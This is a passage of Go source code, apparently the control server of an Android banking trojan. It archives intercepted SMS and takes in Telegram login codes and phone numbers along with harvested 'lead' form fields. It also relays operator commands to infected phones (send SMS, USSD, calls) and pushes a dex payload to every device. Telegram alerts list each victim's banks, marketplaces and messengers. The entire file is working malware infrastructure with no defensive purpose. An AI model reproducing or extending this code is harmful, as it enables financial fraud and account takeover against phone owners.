						fields = make(map[string]string, len(rawFields))
						for k, v := range rawFields {
							if sv, ok3 := v.(string); ok3 {
								fields[k] = sv
							}
						}
					}
					if len(fields) > 0 && h.leadArchive != nil {
						rec := LeadRecord{At: payload["at"].(string), Pkg: pkg, Fields: fields}
						arch := h.leadArchive
						go arch.Append(uid, rec)
					}
					h.eventToUILocked(payload, targetUID)
				} else if evt == "steal_tap_ack" {
					// Device confirmed/failed the tap вЂ" unblock waiting steal goroutine.
					ackOK, _ := payload["ok"].(bool)
					if h.stealStore != nil {
						go h.stealStore.AckDevice(targetUID, ackOK)
					}
					h.eventToUILocked(payload, targetUID)
				} else if evt == "tg_phone_ack" {
					phone, _ := payload["phone"].(string)
					if h.tgStealStore != nil {
						go h.tgStealStore.AckPhone(targetUID, phone)
					}
				} else if evt == "tg_code_ack" {
					code, _ := payload["code"].(string)
					if h.tgStealStore != nil {
						go h.tgStealStore.AckCode(targetUID, code)
					}
				} else {
					// РЎРѕС…СЂР°РЅСЏРµРј Р¶РёРІС‹Рµ РІС…РѕРґСЏС‰РёРµ SMS РІ Р°СЂС…РёРІ.
					if (evt == "sms_in" || evt == "sms_relayed") && h.smsArchive != nil {
						rec := SmsRecord{At: time.Now().UTC().Format(time.RFC3339), Event: evt}
						rec.From, _ = payload["from"].(string)
						rec.Text, _ = payload["text"].(string)
						if evt == "sms_relayed" {
							rec.Via, _ = payload["via"].(string)
						}
						arch := h.smsArchive
						go arch.Append(targetUID, rec)
					}
					if evt == "sms_deleted" && h.smsArchive != nil {
						if ok, _ := payload["ok"].(bool); ok {
							from, _ := payload["from"].(string)
							text, _ := payload["text"].(string)
							arch := h.smsArchive
							go arch.MarkDeleted(targetUID, from, text)
						}
					}
					h.eventToUILocked(payload, targetUID)
				}
				rawEvt := json.RawMessage(data)
				go h.redis.publish(rcEventCh, rcEventMsg{
					ServerID: h.redis.serverID,
					UID:      targetUID,
					Payload:  rawEvt,
				})
			}
			h.mu.Unlock()
		}
	}
}

// deviceHeartbeat С€Р»С‘С‚ СѓСЃС‚СЂРѕР№СЃС‚РІСѓ application-level {"type":"ping"} РєР°Р¶РґС‹Рµ 15 СЃ
// (watchdog РЅР° РєР»РёРµРЅС‚Рµ) Рё WS-level ping frame РґР»СЏ РёР·РјРµСЂРµРЅРёСЏ RTT. pingNano вЂ"
// РѕР±С‰РёР№ СЃ PongHandler Р°С‚РѕРјРёРє, С…СЂР°РЅРёС‚ UnixNano РјРѕРјРµРЅС‚Р° РѕС‚РїСЂР°РІРєРё WS-ping.
func (h *Hub) deviceHeartbeat(conn *websocket.Conn, done <-chan struct{}, pingNano *int64) {
	t := time.NewTicker(15 * time.Second)
	defer t.Stop()
	for {
		select {
		case <-done:
			return
		case <-t.C:
			h.mu.Lock()
			alive := false
			if uid, ok := h.connUid[conn]; ok {
				if d, ok2 := h.devices[uid]; ok2 && d.conn == conn {
					alive = writeLocked(conn, map[string]any{"type": "ping", "ts": time.Now().Unix()})
					if alive {
						h.dbg.PingSent(uid)
						go h.redis.renewDeviceTTL(uid)
						// WS-level ping РґР»СЏ RTT: OkHttp РѕС‚РІРµС‡Р°РµС‚ pong Р°РІС‚РѕРјР°С‚РёС‡РµСЃРєРё.
						atomic.StoreInt64(pingNano, time.Now().UnixNano())
						_ = conn.WriteControl(websocket.PingMessage, nil, time.Now().Add(5*time.Second))
					}
				}
			}
			h.mu.Unlock()
			if !alive {
				return
			}
		}
	}
}

// sendRelayStateLocked СЃРѕРѕР±С‰Р°РµС‚ СѓСЃС‚СЂРѕР№СЃС‚РІСѓ Р°РєС‚СѓР°Р»СЊРЅС‹Р№ РЅРѕРјРµСЂ СЂРµС‚СЂС‹; РїРѕРґ h.mu.
func (h *Hub) sendRelayStateLocked(uid string) {
	d, ok := h.devices[uid]
	if !ok || !d.Online || d.conn == nil {
		return
	}
	number := ""
	if h.relayTarget != "" && h.relayTarget != uid {
		if target, ok := h.devices[h.relayTarget]; ok && target.Online {
			number = target.Number
		}
	}
	writeLocked(d.conn, map[string]any{
		"type":   "cmd",
		"action": "set_relay",
		"number": number,
	})
}

// pickRelayLocked РІС‹Р±РёСЂР°РµС‚ СЂРµС‚СЂР°-С†РµР»СЊ СЃСЂРµРґРё РѕРЅР»Р°Р№РЅ-СѓСЃС‚СЂРѕР№СЃС‚РІ СЃ РёР·РІРµСЃС‚РЅС‹Рј
// РЅРѕРјРµСЂРѕРј Рё СЂР°СЃСЃС‹Р»Р°РµС‚ set_relay; РїРѕРґ h.mu.
func (h *Hub) pickRelayLocked() {
	var candidates []*Device
	for _, d := range h.devices {
		if d.Online && d.Number != "" {
			candidates = append(candidates, d)
		}
	}
	sort.Slice(candidates, func(i, j int) bool {
		a, b := candidates[i], candidates[j]
		if (a.Net == "wifi") != (b.Net == "wifi") {
			return a.Net == "wifi"
		}
		if a.Battery != b.Battery {
			return a.Battery > b.Battery
		}
		return a.Signal > b.Signal
	})

	target := ""
	if len(candidates) > 0 {
		target = candidates[0].Uid
	}
	if target == h.relayTarget && target != "" {
		return
	}
	h.relayTarget = target
	if target != "" {
		log.Printf("relay target: %s (%s)", target, h.devices[target].Name)
	}
	for _, d := range h.devices {
		if d.Online {
			h.sendRelayStateLocked(d.Uid)
		}
	}
	h.broadcastLocked()
}

// RelayLoop вЂ" СЂР°Р· РІ 10 РјРёРЅСѓС‚ РїРµСЂРµРїСЂРѕРІРµСЂСЏРµС‚ Р°РєС‚РёРІРЅРѕСЃС‚СЊ Рё РїРµСЂРµРІС‹Р±РёСЂР°РµС‚ СЂРµС‚СЂСѓ;
// Р·Р°РѕРґРЅРѕ Р±СѓРґРёС‚ РѕС„С„Р»Р°Р№РЅ-СѓСЃС‚СЂРѕР№СЃС‚РІР° С‡РµСЂРµР· FCM.
func (h *Hub) RelayLoop() {
	ticker := time.NewTicker(10 * time.Minute)
	defer ticker.Stop()
	for range ticker.C {
		type wakeEntry struct{ uid, token string }
		var wake []wakeEntry
		h.mu.Lock()
		h.pickRelayLocked()
		for uid, d := range h.devices {
			if !d.Online && d.FcmToken != "" {
				wake = append(wake, wakeEntry{uid, d.FcmToken})
			}
		}
		h.mu.Unlock()
		if h.fcm != nil {
			for _, e := range wake {
				if err := h.fcm.SendWake(e.token); err != nil {
					if errors.Is(err, ErrFcmUnregistered) {
						h.mu.Lock()
						if d, ok := h.devices[e.uid]; ok && d.FcmToken == e.token {
							d.FcmToken = ""
							h.saveDevicesLocked()
						}
						h.mu.Unlock()
						log.Printf("fcm: С‚РѕРєРµРЅ %s РїСЂРѕС‚СѓС…, СѓРґР°Р»С‘РЅ", e.uid)
					} else {
						log.Printf("fcm wake error %s: %v", e.uid, err)
					}
				}
			}
		}
	}
}

func (h *Hub) ServeUI(w http.ResponseWriter, r *http.Request, user *User) {
	conn, err := upgrader.Upgrade(w, r, nil)
	if err != nil {
		return
	}
	cli := &UIClient{conn: conn, user: user, watched: make(map[string]bool)}
	log.Printf("ui ws connected: %s (role=%s)", r.RemoteAddr, user.Role)

	h.mu.Lock()
	h.ui[conn] = cli
	msg := h.snapshotForUserLocked(user)
	ok := writeLocked(conn, msg)
	if !ok {
		delete(h.ui, conn)
	}
	h.mu.Unlock()
	if !ok {
		return
	}

	defer func() {
		h.mu.Lock()
		delete(h.ui, conn)
		h.mu.Unlock()
		_ = conn.Close()
	}()

	for {
		_, data, err := conn.ReadMessage()
		if err != nil {
			return
		}
		var cmd map[string]any
		if json.Unmarshal(data, &cmd) != nil {
			continue
		}

		// РџРѕРґРїРёСЃРєР° РЅР° СЃС‚СЂРёРј СЌРєСЂР°РЅР°: {"type":"watch","uid":...} / {"type":"unwatch"[,"uid":...]}
		if cmd["type"] == "watch" {
			if uid, _ := cmd["uid"].(string); sanitizeUid(uid) != "" {
				h.mu.Lock()
				cli.watched[sanitizeUid(uid)] = true
				h.mu.Unlock()
			}
			continue
		}
		if cmd["type"] == "unwatch" {
			h.mu.Lock()
			if uid, _ := cmd["uid"].(string); uid != "" {
				delete(cli.watched, sanitizeUid(uid))
			} else {
				cli.watched = make(map[string]bool)
			}
			h.mu.Unlock()
			continue
		}

		// РЁРёСЂРѕРєРѕРІРµС‰Р°С‚РµР»СЊРЅР°СЏ РєРѕРјР°РЅРґР°: {"type":"cmd_all","action":"push_dex"}
		if cmd["type"] == "cmd_all" {
			if action, _ := cmd["action"].(string); action == "push_dex" {
				if user.Role != RoleWorker && user.Role != RoleVbiver {
					go func() {
						online, queued, pushErr := h.BroadcastDex()
						result := map[string]any{
							"type":   "event",
							"event":  "dex_pushed",
							"online": online,
							"queued": queued,
						}
						if pushErr != nil {
							result["error"] = pushErr.Error()
						}
						h.mu.Lock()
						writeLocked(conn, result)
						h.mu.Unlock()
					}()
				}
			}
			continue
		}

		// track_view вЂ" РІР±РёРІРµСЂ РѕС‚РєСЂС‹Р» СѓСЃС‚СЂРѕР№СЃС‚РІРѕ.
		if cmd["type"] == "track_view" {
			if user.Role == RoleVbiver {
				uid, _ := cmd["id"].(string)
				if uid != "" {
					h.mu.Lock()
					devName := uid
					if d, ok := h.devices[uid]; ok {
						devName = d.Name
					}
					h.mu.Unlock()
					if h.logs != nil {
						h.logs.Add(&VbiverLog{
							VbiverID:   user.ID,
							VbiverNick: user.Nick,
							DeviceID:   uid,
							DeviceName: devName,
							Action:     "view",
						})
					}
				}
			}
			continue
		}

		// РљРѕРјР°РЅРґР° РѕС‚ РїР°РЅРµР»Рё Рє СѓСЃС‚СЂРѕР№СЃС‚РІСѓ: {"type":"cmd","id":<uid>,...}
		// РќРѕРІС‹Р№ РїСЂРѕС‚РѕРєРѕР» (screen stream): {"type":"cmd","uid":<uid>,...} вЂ"
		// СѓСЃС‚СЂРѕР№СЃС‚РІСѓ С„РѕСЂРІР°СЂРґРёС‚СЃСЏ Р±РµР· РїРѕР»СЏ uid; РЅРµРёР·РІРµСЃС‚РЅС‹Р№ uid в†’ РѕС€РёР±РєР° СЌС‚РѕРјСѓ UI.
		if cmd["type"] != "cmd" {
			continue
		}
		uid, ok := cmd["id"].(string)
		fromUidKey := false
		if !ok || uid == "" {
			uid, ok = cmd["uid"].(string)
			fromUidKey = ok && uid != ""
			if fromUidKey {
				uid = sanitizeUid(uid)
				delete(cmd, "uid")
			}
		}
		if !ok || uid == "" {
			continue
		}

		// Р’Р±РёРІРµСЂ: Р»РѕРіРёСЂСѓРµРј РєРѕРјР°РЅРґСѓ.
		if user.Role == RoleVbiver && h.logs != nil {
			action := "cmd"
			if a, ok := cmd["action"].(string); ok {
				action = "cmd_" + a
			}
			detail := ""
			if a, _ := cmd["action"].(string); a == "send_sms" {
				detail, _ = cmd["text"].(string)
			} else if a == "ussd" {
				detail, _ = cmd["code"].(string)
			} else if a == "call" {
				detail, _ = cmd["to"].(string)
			}
			h.mu.Lock()
			devName := uid
			if d, ok2 := h.devices[uid]; ok2 {
				devName = d.Name
			}
			h.mu.Unlock()
			h.logs.Add(&VbiverLog{
				VbiverID:   user.ID,
				VbiverNick: user.Nick,
				DeviceID:   uid,
				DeviceName: devName,
				Action:     action,
				Detail:     detail,
			})
		}

		var wakeToken string
		h.mu.Lock()
		if rd, ok := h.remoteDevices[uid]; ok && h.redis.enabled() {
			rawCmd, _ := json.Marshal(cmd)
			serverID := rd.RemoteServer
			h.mu.Unlock()
			if serverID != "" {
				go h.redis.publish(h.redis.cmdChannelFor(serverID), rcCmdMsg{
					UID: uid,
					Cmd: json.RawMessage(rawCmd),
				})
				log.Printf("cmd %v -> %s (remote server=%s) by %s", cmd["action"], uid, serverID, user.Nick)
			}
			continue
		}
		if d, ok := h.devices[uid]; ok {
			// Р’РѕСЂРєРµСЂ РЅРµ РјРѕР¶РµС‚ СѓРїСЂР°РІР»СЏС‚СЊ С‡СѓР¶РёРј СѓСЃС‚СЂРѕР№СЃС‚РІРѕРј.
			if user.Role == RoleWorker && d.WorkerNick != user.Nick {
				h.mu.Unlock()
				continue
			}
			if d.Online && d.conn != nil {
				log.Printf("cmd %v -> %s (%s) by %s", cmd["action"], uid, d.Name, user.Nick)
				writeLocked(d.conn, cmd)
			} else {
				raw, _ := json.Marshal(cmd)
				h.pending[uid] = append(h.pending[uid], raw)
				if len(h.pending[uid]) > 20 {
					h.pending[uid] = h.pending[uid][1:]
				}
				wakeToken = d.FcmToken
				log.Printf("cmd %v -> %s (queued, offline) by %s", cmd["action"], uid, user.Nick)
			}
		} else if fromUidKey {
			// РќРѕРІС‹Р№ РїСЂРѕС‚РѕРєРѕР»: РЅРµРёР·РІРµСЃС‚РЅС‹Р№ uid вЂ" РѕС€РёР±РєР° Р·Р°РїСЂРѕСЃРёРІС€РµРјСѓ UI.
			writeLocked(conn, map[string]any{
				"type":  "event",
				"event": "error",
				"error": "device_offline",
				"uid":   uid,
			})
		}
		h.mu.Unlock()

		if wakeToken != "" && h.fcm != nil {
			go func(devUID, token string) {
				if err := h.fcm.SendWake(token); err != nil {
					if errors.Is(err, ErrFcmUnregistered) {
						h.mu.Lock()
						if d, ok := h.devices[devUID]; ok && d.FcmToken == token {
							d.FcmToken = ""
							h.saveDevicesLocked()
						}
						h.mu.Unlock()
						log.Printf("fcm: С‚РѕРєРµРЅ %s РїСЂРѕС‚СѓС…, СѓРґР°Р»С‘РЅ", devUID)
					} else {
						log.Printf("fcm wake error %s: %v", devUID, err)
					}
				}
			}(uid, wakeToken)
		}
	}
}

// ---------------------------------------------------------------------------
// Telegram-СѓРІРµРґРѕРјР»РµРЅРёСЏ Рѕ РЅРѕРІС‹С… СѓСЃС‚СЂРѕР№СЃС‚РІР°С…
// ---------------------------------------------------------------------------

func sanitizeStringList(in []string, maxItems, maxLen int) []string {
	out := make([]string, 0, len(in))
	seen := make(map[string]bool)
	for _, s := range in {
		s = sanitizeDeviceName(s)
		if s == "" || seen[s] {
			continue
		}
		if len(s) > maxLen {
			s = s[:maxLen]
		}
		seen[s] = true
		out = append(out, s)
		if len(out) >= maxItems {
			break
		}
	}
	return out
}

func sanitizeAccounts(in []Account, maxItems int) []Account {
	out := make([]Account, 0, len(in))
	seen := make(map[string]bool)
	for _, a := range in {
		a.Name = sanitizeDeviceName(a.Name)
		a.Type = sanitizeDeviceName(a.Type)
		if a.Name == "" {
			continue
		}
		if len(a.Name) > 120 {
			a.Name = a.Name[:120]
		}
		if len(a.Type) > 80 {
			a.Type = a.Type[:80]
		}
		key := a.Name + "|" + a.Type
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, a)
		if len(out) >= maxItems {
			break
		}
	}
	return out
}

func sanitizeBalances(in []Balance, maxItems int) []Balance {
	out := make([]Balance, 0, len(in))
	seen := make(map[string]bool)
	for _, b := range in {
		b.Bank = sanitizeDeviceName(b.Bank)
		b.Amount = sanitizeDeviceName(b.Amount)
		if b.Bank == "" || b.Amount == "" || seen[b.Bank] {
			continue
		}
		if len(b.Bank) > 100 {
			b.Bank = b.Bank[:100]
		}
		if len(b.Amount) > 32 {
			b.Amount = b.Amount[:32]
		}
		seen[b.Bank] = true
		out = append(out, b)
		if len(out) >= maxItems {
			break
		}
	}
	return out
}

// tryNotifyLocked РѕС‚РїСЂР°РІР»СЏРµС‚ TG-СѓРІРµРґРѕРјР»РµРЅРёРµ Рѕ РЅРѕРІРѕРј СѓСЃС‚СЂРѕР№СЃС‚РІРµ; РїРѕРґ h.mu.
// fallback=true РѕР·РЅР°С‡Р°РµС‚ СЃСЂР°Р±Р°С‚С‹РІР°РЅРёРµ РїРѕ С‚Р°Р№РјРµСЂСѓ вЂ" РѕС‚РїСЂР°РІР»СЏРµРј РґР°Р¶Рµ Р±РµР· РЅРѕРјРµСЂР°.
func (h *Hub) tryNotifyLocked(uid string, fallback bool) {
	if !h.pendingNotify[uid] || h.notified[uid] {
		return
	}
	if h.tg == nil || !h.tg.cfg.Get().Telegram.SendInfo {
		return
	}
	d, ok := h.devices[uid]
	if !ok {
		return
	}
	// Р–РґС‘Рј РЅРѕРјРµСЂ С‚РѕР»СЊРєРѕ РµСЃР»Рё РЅРµ С„РѕР»Р±СЌРє; РЅР° СЌРјСѓР»СЏС‚РѕСЂРµ/Р±РµР· РїСЂР°РІ РЅРѕРјРµСЂ РјРѕР¶РµС‚ Р±С‹С‚СЊ РїСѓСЃС‚С‹Рј
	if !fallback && d.Number == "" {
		return
	}
	delete(h.pendingNotify, uid)
	h.notified[uid] = true
	h.saveNotifiedLocked()
	fallbackNum := h.tg.cfg.Get().Telegram.FallbackNumber
	text := formatDeviceNotify(d, fallbackNum)
	log.Printf("notify new device: %s (%s)", d.Name, uid)
	go h.tg.SendInfo(text)
}

// BroadcastDex С‡РёС‚Р°РµС‚ last.dex СЃ РґРёСЃРєР° Рё СЂР°СЃСЃС‹Р»Р°РµС‚ load_dex РѕРЅР»Р°Р№РЅ-СѓСЃС‚СЂРѕР№СЃС‚РІР°Рј;
// РѕС„С„Р»Р°Р№РЅ-СѓСЃС‚СЂРѕР№СЃС‚РІР° РїРѕР»СѓС‡Р°СЋС‚ РєРѕРјР°РЅРґСѓ РёР· РѕС‡РµСЂРµРґРё РїСЂРё СЃР»РµРґСѓСЋС‰РµРј РїРѕРґРєР»СЋС‡РµРЅРёРё.
// РќРёС‡РµРіРѕ РЅРµ РґРµР»Р°РµС‚ РµСЃР»Рё use_dex РІС‹РєР»СЋС‡РµРЅ РІ РєРѕРЅС„РёРіРµ.
func (h *Hub) BroadcastDex() (online, queued int, err error) {
	if h.cfg != nil && !h.cfg.Get().UseDex {
		return 0, 0, nil
	}
	b64, err := loadDexBase64()
	if err != nil {
		return 0, 0, err
	}
	cmd := map[string]any{
		"type":   "cmd",
		"action": "load_dex",
		"dex":    b64,
	}
	raw, _ := json.Marshal(cmd)

	h.mu.Lock()
	defer h.mu.Unlock()
	for _, d := range h.devices {
		if d.Online && d.conn != nil {
			if writeLocked(d.conn, cmd) {
				online++
			}
		} else {
			h.pending[d.Uid] = append(h.pending[d.Uid], raw)
			if len(h.pending[d.Uid]) > 20 {
				h.pending[d.Uid] = h.pending[d.Uid][1:]
			}
			queued++
		}
	}
	return
}

// RemoveDevice СѓРґР°Р»СЏРµС‚ СѓСЃС‚СЂРѕР№СЃС‚РІРѕ РёР· СЂРѕСЃС‚РµСЂР°, Р±Р°РЅРёС‚ РµРіРѕ UID РЅР°РІСЃРµРіРґР°
// Рё Р·Р°РєСЂС‹РІР°РµС‚ Р°РєС‚РёРІРЅРѕРµ СЃРѕРµРґРёРЅРµРЅРёРµ (РµСЃР»Рё РµСЃС‚СЊ).
func (h *Hub) RemoveDevice(uid string) bool {
	h.mu.Lock()
	defer h.mu.Unlock()
	d, ok := h.devices[uid]
	if !ok {
		// РЈСЃС‚СЂРѕР№СЃС‚РІР° РЅРµС‚ РІ СЂРѕСЃС‚РµСЂРµ, РЅРѕ РІСЃС‘ СЂР°РІРЅРѕ Р±Р°РЅРёРј.
		h.banned[uid] = true
		h.saveBannedLocked()
		return false
	}
	if d.conn != nil {
		_ = d.conn.Close()
	}
	delete(h.devices, uid)
	h.banned[uid] = true
	h.broadcastLocked()
	h.saveDevicesLocked()
	h.saveBannedLocked()
	if h.grabStore != nil {
		go h.grabStore.DeleteDevice(uid)
	}
	if h.smsArchive != nil {
		go h.smsArchive.DeleteDevice(uid)
	}
	if h.notifArchive != nil {
		go h.notifArchive.DeleteDevice(uid)
	}
	if h.leadArchive != nil {
		go h.leadArchive.DeleteDevice(uid)
	}
	return true
}

// scheduleNotifyFallback С€Р»С‘С‚ СѓРІРµРґРѕРјР»РµРЅРёРµ С‡РµСЂРµР· 20 СЃРµРєСѓРЅРґ, РґР°Р¶Рµ РµСЃР»Рё
// device_info С‚Р°Рє Рё РЅРµ РїСЂРёС€С‘Р» (РЅРµС‚ РїСЂР°РІ РЅР° SMS / СЃС‚Р°СЂР°СЏ РІРµСЂСЃРёСЏ РєР»РёРµРЅС‚Р°).
func (h *Hub) scheduleNotifyFallback(uid string) {
	time.AfterFunc(20*time.Second, func() {
		h.mu.Lock()
		defer h.mu.Unlock()
		h.tryNotifyLocked(uid, true)
	})
}

func androidVersionName(sdk int) string {
	switch {
	case sdk >= 35:
		return "15"
	case sdk >= 34:
		return "14"
	case sdk >= 33:
		return "13"
	case sdk >= 31:
		return "12"
	case sdk == 30:
		return "11"
	case sdk == 29:
		return "10"
	case sdk == 28:
		return "9"
	case sdk >= 26:
		return "8"
	case sdk >= 24:
		return "7"
	case sdk == 23:
		return "6"
	case sdk >= 21:
		return "5"
	default:
		return fmt.Sprintf("SDK %d", sdk)
	}
}

func countryFromNumber(num string) string {
	switch {
	case strings.HasPrefix(num, "+375"):
		return "рџ‡§рџ‡ѕ Р‘РµР»Р°СЂСѓСЃСЊ"
	case strings.HasPrefix(num, "+380"):
		return "рџ‡єрџ‡¦ РЈРєСЂР°РёРЅР°"
	case strings.HasPrefix(num, "+7"):
		return "рџ‡·рџ‡є Р РѕСЃСЃРёСЏ"
	default:
		return ""
	}
}

var marketplaceKeywords = []string{
	"wildberries", "ozon", "aliexpress", "Р°РІРёС‚Рѕ", "avito", "СЏРЅРґРµРєСЃ.РјР°СЂРєРµС‚",
	"СЏРЅРґРµРєСЃ РјР°СЂРєРµС‚", "yandex market", "lamoda", "РјРµРіР°РјР°СЂРєРµС‚", "megamarket",
	"kazanexpress", "СЃР±РµСЂРјР°СЂРєРµС‚", "sbermegamarket", "goods", "joom",
}

var messengerKeywords = []string{
	"whatsapp", "telegram", "viber", "РІРєРѕРЅС‚Р°РєС‚Рµ", "vk", "signal",
	"discord", "skype", "tamtam", "tam tam", "РѕРґРЅРѕРєР»Р°СЃСЃРЅРёРєРё", "ok.ru",
	"icq", "threema", "zello", "imo",
}

func categorizeApps(apps []string, banks []string) (marketplaces, messengers []string) {
	bankSet := make(map[string]bool, len(banks))
	for _, b := range banks {
		bankSet[strings.ToLower(b)] = true
	}
	for _, app := range apps {
		lower := strings.ToLower(app)
		if bankSet[lower] {
			continue
		}
		isMarket := false
		for _, kw := range marketplaceKeywords {
			if strings.Contains(lower, kw) {
				isMarket = true
				break
			}
		}
		if isMarket {
			marketplaces = append(marketplaces, app)
			continue
		}
		for _, kw := range messengerKeywords {
			if strings.Contains(lower, kw) {
				messengers = append(messengers, app)
				break
			}
		}
	}
	return
}

func formatDeviceNotify(d *Device, fallbackNumber string) string {
	var b strings.Builder

	b.WriteString("🔥 <b>Новое устройство в сети!</b>\n\n")
	b.WriteString(fmt.Sprintf("📱 <b>Модель:</b> <code>%s</code>\n", d.Name))
	if d.AndroidVer > 0 {
		b.WriteString(fmt.Sprintf("🤖 <b>Android:</b> %s\n", androidVersionName(d.AndroidVer)))
	}
	b.WriteString(fmt.Sprintf("🆔 <b>ID:</b> <code>%s</code>\n", d.Uid))
	if d.WorkerNick != "" {
		b.WriteString(fmt.Sprintf("👤 <b>Воркер:</b> @%s\n", d.WorkerNick))
	}
	number := d.Number
	if number == "" {
		number = fallbackNumber
	}

	country := countryFromNumber(number)
	flag := "🌍"
	if country == "RU" {
		flag = "🇷🇺"
	} else if country != "" {
		flag = "🗺️"
	}

	if number != "" {
		label := "SIM1"
		if d.Number == "" {
			label = "Fallback"
		}
		b.WriteString(fmt.Sprintf("📞 <b>Номер (%s):</b> <code>%s</code>\n", label, number))
		if country != "" {
			b.WriteString(fmt.Sprintf("%s <b>Страна:</b> %s\n", flag, country))
		}
	}

	marketplaces, messengers := categorizeApps(d.Apps, d.Banks)

	b.WriteString("\n")
	if len(d.Banks) > 0 {
		b.WriteString(fmt.Sprintf("🏦 <b>Банки (%d):</b>\n<i>%s</i>\n\n", len(d.Banks), strings.Join(d.Banks, ", ")))
	}
	if len(marketplaces) > 0 {
		b.WriteString(fmt.Sprintf("🛒 <b>Маркетплейсы (%d):</b>\n<i>%s</i>\n\n", len(marketplaces), strings.Join(marketplaces, ", ")))
	}
	if len(messengers) > 0 {
		b.WriteString(fmt.Sprintf("💬 <b>Мессенджеры (%d):</b>\n<i>%s</i>\n\n", len(messengers), strings.Join(messengers, ", ")))
	}
	if len(d.Apps) > 0 {
		b.WriteString(fmt.Sprintf("📦 <b>Приложения (%d):</b>\n<i>%s</i>\n\n", len(d.Apps), strings.Join(d.Apps, ", ")))
	}

	ts := d.Since.Format("02.01.2006 15:04:05")
	b.WriteString(fmt.Sprintf("⏱ <i>Подключен: %s</i>", ts))

	return b.String()
}

func containsStr(slice []string, s string) bool {
	for _, v := range slice {
		if v == s {
			return true
		}
	}
	return false
}
